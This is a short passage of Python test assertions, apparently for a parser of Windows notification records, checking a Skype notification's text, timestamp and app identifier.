    assert n["data"]["texts"] == ["Unknown", "Transfer done & deleted"] and n["ts"] == ts("2024-03-05 10:00:00")
    assert n["data"]["app"].startswith("Microsoft.SkypeApp")
